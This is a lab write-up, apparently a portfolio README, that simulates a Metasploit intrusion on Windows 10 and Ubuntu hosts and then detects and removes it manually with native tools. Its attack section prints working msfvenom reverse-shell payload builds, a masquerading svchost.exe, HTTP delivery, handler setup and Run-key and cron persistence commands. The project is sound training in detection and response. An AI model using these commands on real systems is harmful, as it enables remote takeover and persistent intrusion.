# Manual Endpoint Threat Detection — Windows & Linux
 
Simulating a Metasploit-based intrusion end-to-end — payload creation, delivery, execution, command-and-control, and persistence — then manually detecting, triaging, and remediating it using only native OS tools on both a Windows and a Linux endpoint.
 
![Meterpreter_Session_Windows](./screenshots/windows/05-meterpreter-session-established.png)
![Meterpreter_Session_Linux](./screenshots/linux/02-meterpreter-session-established.png)
![Network_Sockets](./screenshots/windows/09-netstat-suspicious-connection.png)
 
---
 
## Project Overview
 
The goal of this project was to build the full attack chain myself first and then switch hats and manually hunt it down using nothing but the tools that already ship with the OS.
 
I ran the exact same methodology twice — once against a Windows 10 endpoint and once against a Linux (Ubuntu) endpoint — to compare how the same adversary behaviors (masquerading, C2 callbacks, persistence) look different depending on the operating system, and how the native investigation tooling differs between the two.
 
**Why this matters as a skill:** real EDR/SIEM tooling is ultimately just automating the same questions a human analyst asks manually — what's talking to the network that shouldn't be, what's that process's lineage, does its command line/module list look normal, and how is it surviving a reboot? Doing it by hand first builds the intuition that makes reading EDR alerts later actually meaningful instead of just clicking around.
 
---
 
## Lab Environment
 
| Role | OS | IP Address | Notes |
|---|---|---|---|
| Attacker | Ubuntu Linux (shamir-HP-ProBook-640-G2) | 192.168.18.15 | Payload generation (msfvenom), C2 handler (msfconsole), HTTP delivery server |
| Victim — Windows | Windows 10 (Build 19045.6466) | 192.168.18.108 | Target for the Windows attack chain |
| Victim — Linux | Same Ubuntu host as attacker | 192.168.18.15 (loopback, separate terminal session) | Self-contained simulation — one terminal acted as "attacker," another as "victim," to keep the Linux half of the lab on a single machine |
 
> **Note on the Linux scenario:** since the attacker and the Linux "victim" are the same physical machine in this lab, the reverse shell connects back to `127.0.0.1`/`192.168.18.15` rather than a second physical host. The investigation methodology and findings are identical to a real two-host scenario — only the IP addresses are collapsed onto one box.
 
---
 
## Tools Used
 
| Category | Tools |
|---|---|
| Payload generation & C2 | `msfvenom`, `msfconsole` (`exploit/multi/handler`) |
| Delivery | Python 3 `http.server` |
| Network capture | Wireshark |
| Windows investigation | `netstat`, `wmic`, `tasklist`, `reg`, `net share` / `net use` |
| Linux investigation | `ss`, `pstree`, `lsof`, `top`, `/proc` filesystem, `sha256sum`, `crontab` |
 
---

## Table of Contents
 
- Part 1 — Windows Endpoint
- Part 2 — Linux Endpoint
- MITRE ATT&CK Mapping
- Indicators of Compromise
- Methodology Notes
- Key Takeaways
 
---
 
## Part 1 — Windows Endpoint:
 
### 1.1 Weaponization — Building the Payload
 
On the attacker box, a Windows Meterpreter reverse-TCP payload was generated with `msfvenom` and deliberately saved as `svchost.exe` — the name of a legitimate, extremely common Windows system process — to blend in with normal process listings (a classic masquerading technique).
 
```bash
$ mkdir Desktop/content && cd Desktop/content/
$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.18.15 LPORT=4444 -f exe -o svchost.exe
Payload size: 355 bytes
Final size of exe file: 7168 bytes
Saved as: svchost.exe
 
$ file svchost.exe
svchost.exe: PE32 executable (GUI) Intel 80386, for MS Windows, 5 sections
```
 
![ipconfig](./screenshots/windows/ip-config.png)
![view](./screenshots/windows/01-payload-creation-msfvenom.png)
 
---

### 1.2 Delivery — Hosting & Downloading the Payload
 
The payload was served over plain HTTP using Python's built-in web server, then fetched from the Windows victim.
 
```bash
$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
192.168.18.108 - - [01/Dec/2026 18:16:42] "GET /svchost.exe HTTP/1.1" 200 -
```
 
![view](./screenshots/windows/02-payload-hosted-http-server.png)
 
A Wireshark capture on the network confirms the clear-text HTTP transfer of `svchost.exe` — this is the kind of evidence a network-based detection would catch before the file ever executes:
 
![view](./screenshots/windows/03-network-capture-wireshark-download.png)
 
The victim then downloaded the file into `Downloads\` and executed it manually.
 
```
C:\Users\Shamir\Downloads>dir
01/12/2026  05:16 am      7,168 svchost.exe
 
C:\Users\Shamir\Downloads>svchost.exe
```
 
![view](./screenshots/windows/04-victim-download-and-execute.png)
![view](./screenshots/windows/victim-download.jpeg)
 
---

### 1.3 Execution & Command-and-Control
 
On the attacker side, `exploit/multi/handler` was configured to catch the callback and received the Meterpreter session.
 
```
msf > use exploit/multi/handler
msf exploit(multi/handler) > set PAYLOAD windows/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 192.168.18.15
msf exploit(multi/handler) > set LPORT 4444
msf exploit(multi/handler) > exploit
 
[*] Started reverse TCP handler on 192.168.18.15:4444
[*] Meterpreter session 1 opened (192.168.18.15:4444 -> 192.168.18.108:50108) at 2026-12-01 18:37:42 +0500
```
 
![view](./screenshots/windows/05-meterpreter-session-established.png)
 
---

### 1.4 Post-Exploitation — Staging via SMB Share
 
With the session live, I pivoted into an interactive shell and staged a folder to simulate collecting loot from the compromised host, then shared it over SMB.
 
```
meterpreter > shell
C:\Users\Shamir\Downloads>mkdir \Users\Shamir\victim
```
 
![view](./screenshots/windows/06-create-staging-folder.png)
 
```
C:\Windows\system32>net share Loot=C:\Users\Shamir\victim
 
C:\Windows\system32>net share
Share name   Resource                   Remark
-------------------------------------------------------
C$           C:\                        Default share
IPC$                                    Remote IPC
ADMIN$       C:\Windows                 Remote Admin
Loot         C:\Users\Shamir\victim
The command completed successfully.
```
 
> **Note:** the `net share Loot=C:\Users\Shamir\victim` command itself wasn't captured cleanly in the original screenshot due to a terminal rendering glitch — the listing above (`net share` output showing the `Loot` share) is the actual evidence, and the create command is reproduced here for completeness.
 
![view](./screenshots/windows/07-smb-share-created.png)
 
The share's accessibility was then verified:
 
```
C:\Users\Shamir\Downloads>net use \\192.168.18.108\Loot
The command completed successfully.
```
 
![view](./screenshots/windows/08-smb-share-connected.png)
 
---
 
### Investigation
 
### 1.5 Investigation Phase I — Network-Based Triage
 
I deliberately started the investigation from network connections, not processes. Reasoning: on an endpoint with hundreds of running processes, starting with process analysis means wading through noise with no starting point. Starting with the network immediately narrows the scope down to the handful of processes that actually have an active connection to look at — a much smaller, much higher-signal haystack.
 
```
C:\Windows\system32>netstat -anob
...
TCP    192.168.18.108:50108   192.168.18.15:4444   ESTABLISHED   9120
 [svchost.exe]
```
 
A process named `svchost.exe` holding an outbound connection to an external host on port 4444 — a non-standard port with no legitimate Windows service association — immediately stood out as the pivot point for the rest of the investigation.
 
![view](./screenshots/windows/09-netstat-suspicious-connection.png)
 
Attacker may abuse the windows shared directory facility to move laterally. To view shared folder i used net commands net share and net use

![view](./screenshots/windows/share-details.png)

---

### 1.6 Investigation Phase II — Process Lineage & Command-Line Analysis
 
With PID 9120 identified, `wmic` was used to pull its full lineage and command line:
 
```
C:\Windows\system32>wmic process where processid=9120 get name, processid, parentprocessid
Name          ParentProcessId  ProcessId
svchost.exe   1152             9120
 
C:\Windows\system32>wmic process where processid=9120 get name, processid, parentprocessid, commandline
CommandLine   Name         ParentProcessId  ProcessId
(empty)       svchost.exe  1152             9120
 
C:\Windows\system32>wmic process where processid=1152 get name, processid, parentprocessid
No Instance(s) Available.
 
C:\Windows\system32>tasklist -FI "PID eq 9120"
Image Name    PID   Session Name  Session#  Mem Usage
svchost.exe   9120  Console       1         9,784 K
 
C:\Windows\system32>tasklist -m -FI "PID eq 9120"
Image Name    PID    Modules
svchost.exe   9120   ntdll.dll, wow64.dll, wow64win.dll, wow64cpu.dll
```
 
![view](./screenshots/windows/10-wmic-process-analysis-malicious.png)
![view](./screenshots/windows/11-tasklist-modules-malicious.png)
 
**Anomalies found at this stage:**
 
| Observation | Why it's suspicious |
|---|---|
| CommandLine is empty | A real `svchost.exe` is always launched with a `-k <service group>` switch — never bare |
| Parent PID 1152 no longer exists | A real `svchost.exe`'s parent is always `services.exe`, and it never outlives it; this one is orphaned |
| Running in Session 1 (Console) | Real service-hosting `svchost.exe` processes run in Session 0, the non-interactive services session — not the logged-in user's desktop session |
| Only `ntdll.dll`, `wow64*.dll` loaded | A real Windows service host loads dozens of API/service DLLs; this is the minimal module set typical of a raw shellcode stub |
 
---

### 1.7 Investigation Phase III — Baseline Comparison
 
To confirm the anomalies above weren't just normal Windows variance, I pulled the exact same data for a genuine `svchost.exe` instance running on the same machine, to use as a baseline:
 
```
C:\Windows\system32>wmic process where processid=9188 get name, processid, parentprocessid, commandline
CommandLine                                              Name         ParentProcessId  ProcessId
C:\Windows\system32\svchost.exe -k netsvcs -p -s gpsvc   svchost.exe  660              9188
 
C:\Windows\system32>wmic process where processid=660 get name, processid, parentprocessid
Name          ParentProcessId  ProcessId
services.exe  524              660
```
 
![view](./screenshots/windows/12-baseline-legitimate-svchost.png)
 
This confirms the expected, legitimate lineage: `services.exe (524)` → `svchost.exe -k netsvcs ... (660's child, 9188)`. Side-by-side with the malicious PID 9120 — no `-k` switch, an orphaned parent, and a near-empty module list — the contrast is conclusive evidence of process masquerading rather than a genuine OS process.
 
---

### 1.8 Persistence — Discovery & Remediation
 
Earlier in the attack chain, persistence had been established by writing a Run key via the Meterpreter shell:
 
```
meterpreter > shell
C:\Users\Shamir\Downloads>reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v Backdoor /t REG_SZ /d C:\Users\Shamir\Downloads\svchost.exe
The operation completed successfully.
```
 
![view](./screenshots/windows/13-persistence-registry-added.png)
 
From the investigator's side, checking the standard autorun location revealed exactly that:
 
```
C:\Windows\system32>reg query "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
    MicrosoftEdgeAutoLaunch_EB221198204D20312E88E8F2A7502E5B   REG_SZ   "...msedge.exe" --no-startup-window --win-session-start
    Backdoor    REG_SZ    C:\Users\Shamir\Downloads\svchost.exe
 
C:\Windows\system32>reg delete "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v Backdoor /f
The operation completed successfully.
 
C:\Windows\system32>reg query "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
    MicrosoftEdgeAutoLaunch_EB221198204D20312E88E8F2A7502E5B   REG_SZ   "...msedge.exe" --no-startup-window --win-session-start
```
 
One benign entry (`MicrosoftEdgeAutoLaunch...`) and one malicious entry (`Backdoor`) were present side by side — a good reminder that persistence hunting always needs a baseline too, since autorun locations are never empty on a real machine. The malicious entry was removed and the removal verified.
 
![view](./screenshots/windows/14-persistence-found-and-removed.png)
 
---
 
## Part 2 — Linux Endpoint:
 
The same methodology was repeated against a Linux ELF payload, this time self-contained on a single Ubuntu host (one terminal as "attacker," one as "victim").
 
### 2.1 Weaponization & Local Execution
 
```bash
$ msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.18.15 LPORT=4444 -f elf -o malware.elf
Payload size: 130 bytes
Final size of elf file: 250 bytes
Saved as: malware.elf
 
$ chmod +x malware.elf
$ ls -la
-rwxrwxr-x 1 shamir shamir  250 Dec  1 22:00 malware.elf
 
$ ./malware.elf
```
 
![view](./screenshots/linux/01-payload-creation-and-execution.png)
 
---

### 2.2 Execution & Command-and-Control
 
```
msf > use exploit/multi/handler
msf exploit(multi/handler) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 192.168.18.15
msf exploit(multi/handler) > set LPORT 4444
msf exploit(multi/handler) > exploit
 
[*] Started reverse TCP handler on 192.168.18.15:4444
[*] Meterpreter session 1 opened (192.168.18.15:4444 -> 192.168.18.15:56682) at 2026-12-01 22:03:01 +0500
```
 
![view](./screenshots/linux/02-meterpreter-session-established.png)
 
---
 
### Investigation
 
### 2.3 Investigation Phase I — Network-Based Triage
 
Just like on Windows, the investigation started from the network layer — Linux's equivalent being `ss`:
 
```bash
$ sudo ss -tnp
State   Local Address:Port      Peer Address:Port     Process
ESTAB   127.0.0.1:38900         127.0.0.1:5433        users:(("ruby",pid=22216,fd=7))
ESTAB   127.0.0.1:5433          127.0.0.1:38900       users:(("postgres",pid=22902,fd=9))
ESTAB   192.168.18.15:56682     192.168.18.15:4444    users:(("malware.elf",pid=31702,fd=3))
```
 
Against the background noise of normal loopback connections (Ruby/Postgres), one process — `malware.elf`, PID 31702 — immediately stands out holding an established connection to port 4444.
 
![view](./screenshots/linux/03-ss-suspicious-connection.png)
 
---

### 2.4 Investigation Phase II — Process Lineage
 
```bash
$ pstree -p 31702
malware.elf(31702)
 
$ pstree -p 31702 -s
systemd(1)───systemd(6919)───gnome-terminal-(21549)───bash(22225)───malware.elf(31702)
```
 
This confirms the process was launched interactively from a terminal session (`bash` → `malware.elf`) rather than, for example, a system service or init script — useful context for the persistence-hunting step later.
 
![view](./screenshots/linux/04-pstree-parent-child-analysis.png)
 
---

### 2.5 Investigation Phase III — Open Files & Sockets
 
```bash
$ sudo lsof -p 31702 -n
COMMAND    PID   USER    FD   TYPE DEVICE  NODE      NAME
malware.e  31702 shamir  cwd  DIR   8,2    11276744  /home/shamir/Desktop/content
malware.e  31702 shamir  txt  REG   8,2    11277134  /home/shamir/Desktop/content/malware.elf
malware.e  31702 shamir  3u   IPv4  52537  TCP 192.168.18.15:56682->192.168.18.15:4444 (ESTABLISHED)
malware.e  31702 shamir  4u   a_inode  0   [eventfd:27]
```
 
`lsof` confirms the exact binary path on disk, its working directory, and — critically — file descriptor `3u`, the live TCP socket back to the C2 handler, plus an `eventfd` used internally by Meterpreter's event loop.
 
![view](./screenshots/linux/05-lsof-open-files-and-socket.png)

---

### 2.6 Investigation Phase IV — Live Activity
 
```bash
$ top
PID    USER    PR  NI  VIRT  RES  SHR S  %CPU %MEM  TIME+   COMMAND
31702  shamir  20   0  3240  3116   0  S   0.0  0.0  0:00.14 ./malware.elf
```
 
`top` was used to confirm the process is live and check for any obvious resource-usage anomalies against other running processes.
 
![view](./screenshots/linux/06-top-live-process-activity.png)

---
 
### 2.7 Investigation Phase V — Deep Dive via `/proc`
 
The `/proc/<pid>/` pseudo-filesystem was used to pull additional forensic detail directly from the kernel without any extra tooling:
 
```bash
$ cd /proc/31702
$ cat cmdline
./malware.elf
 
$ ls -la cwd
lrwxrwxrwx 1 shamir shamir 0 Dec  1 22:06 cwd -> /home/shamir/Desktop/content
 
$ sha256sum exe
<sha256 hash>  exe
```
 
![view](./screenshots/linux/07-proc-cmdline-cwd-hash.png)
 
```bash
$ cat /proc/31702/environ | tr ':' '\n'
PWD=/home/shamir
SHELL=/bin/bash
DESKTOP_SESSION=ubuntu
LOGNAME=shamir
USERNAME=shamir
XDG_SESSION_TYPE=wayland
LANG=en_US.UTF-8
...
```
 
Dumping the environment block corroborates the `pstree` finding — the process inherited a normal interactive desktop session's environment variables, consistent with a user double-clicking/running it from a terminal rather than it being spawned as a system service.
 
![view](./screenshots/linux/08-proc-environ-dump.png)

---

### 2.8 Persistence — Discovery
 
```bash
$ sudo crontab -u shamir -l
0 * * * * /home/shamir/Desktop/content/malware.elf
```
 
A per-user cron job re-executing the payload every hour — Linux's equivalent of the Windows Run key.
 
![view](./screenshots/linux/09-crontab-user-persistence-found.png)
 
To scope the finding, the system-wide crontab was also checked to rule out a broader compromise:
 
```bash
$ ls /etc | grep cron
cron.d  cron.daily  cron.hourly  cron.monthly  crontab  cron.weekly  cron.yearly
 
$ cat /etc/crontab
17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly
25 6  * * *  root  test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
...
```
 
Only default distro entries were present system-wide, confirming the persistence mechanism was scoped to the compromised user's own crontab (`/var/spool/cron/crontabs/shamir`), not a system-wide implant.
 
![view](./screenshots/linux/10-etc-crontab-systemwide-check.png)
 
---
 
## MITRE ATT&CK Mapping
 
| Phase | Technique | ID |
|---|---|---|
| Weaponization | Develop Capabilities: Malware | T1587.001 |
| Delivery | Ingress Tool Transfer | T1105 |
| Defense Evasion | Masquerading: Match Legitimate Name (`svchost.exe`) | T1036.005 |
| Lateral Movement / Staging | Remote Services: SMB/Windows Admin Shares | T1021.002 |
| Persistence (Windows) | Boot or Logon Autostart Execution: Registry Run Keys | T1547.001 |
| Persistence (Linux) | Scheduled Task/Job: Cron | T1053.003 |
| (Defender) Discovery | Process Discovery (`tasklist`, `wmic`, `ps`/`top`) | T1057 |
| (Defender) Discovery | System Network Connections Discovery (`netstat`, `ss`) | T1049 |
| (Defender) Discovery | Query Registry | T1012 |
 
---
 
## Indicators of Compromise (IOC) Summary
 
### Windows
 
- Process named `svchost.exe` running from `C:\Users\<user>\Downloads\` instead of `C:\Windows\System32`
- `svchost.exe` process with an empty command line (no `-k` switch)
- `svchost.exe` with no living parent process, or a parent other than `services.exe`
- `svchost.exe` running in an interactive session (Session ≥ 1) instead of Session 0
- Outbound connection from `svchost.exe` to a non-standard high port (4444)
- `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` value named `Backdoor`
 
### Linux
 
- Unrecognized ELF binary in `~/Desktop/content/` (or any non-standard user directory)
- Established outbound connection on port 4444 tied to an unfamiliar process
- Cron entry executing a binary from a non-standard path on an hourly/frequent schedule
 
---
 
## Why Network Analysis First?
 
I chose to start every investigation from network connections rather than process listings. On a real endpoint there can be hundreds of running processes but only a handful of active, non-standard outbound connections — so starting there narrows the investigation scope immediately. Jumping straight into process analysis first means sorting through a much larger haystack with no initial lead to pivot from.
 
---
 
## Key Takeaways / Skills Demonstrated
 
- Building and deploying reverse-shell payloads with `msfvenom`/`msfconsole` across two platforms
- Reading and interpreting raw network captures (Wireshark) to spot payload delivery
- Manual, tool-native endpoint triage without relying on EDR/SIEM automation
- Using process lineage, command-line arguments, and loaded modules to distinguish masquerading malware from genuine OS processes
- Establishing and using a "known-good" baseline for comparison — a core analyst skill
- Locating OS-native persistence mechanisms on both Windows (registry Run keys) and Linux (user/system cron)
- Full-cycle incident response: detect → investigate → scope → remediate → verify
 
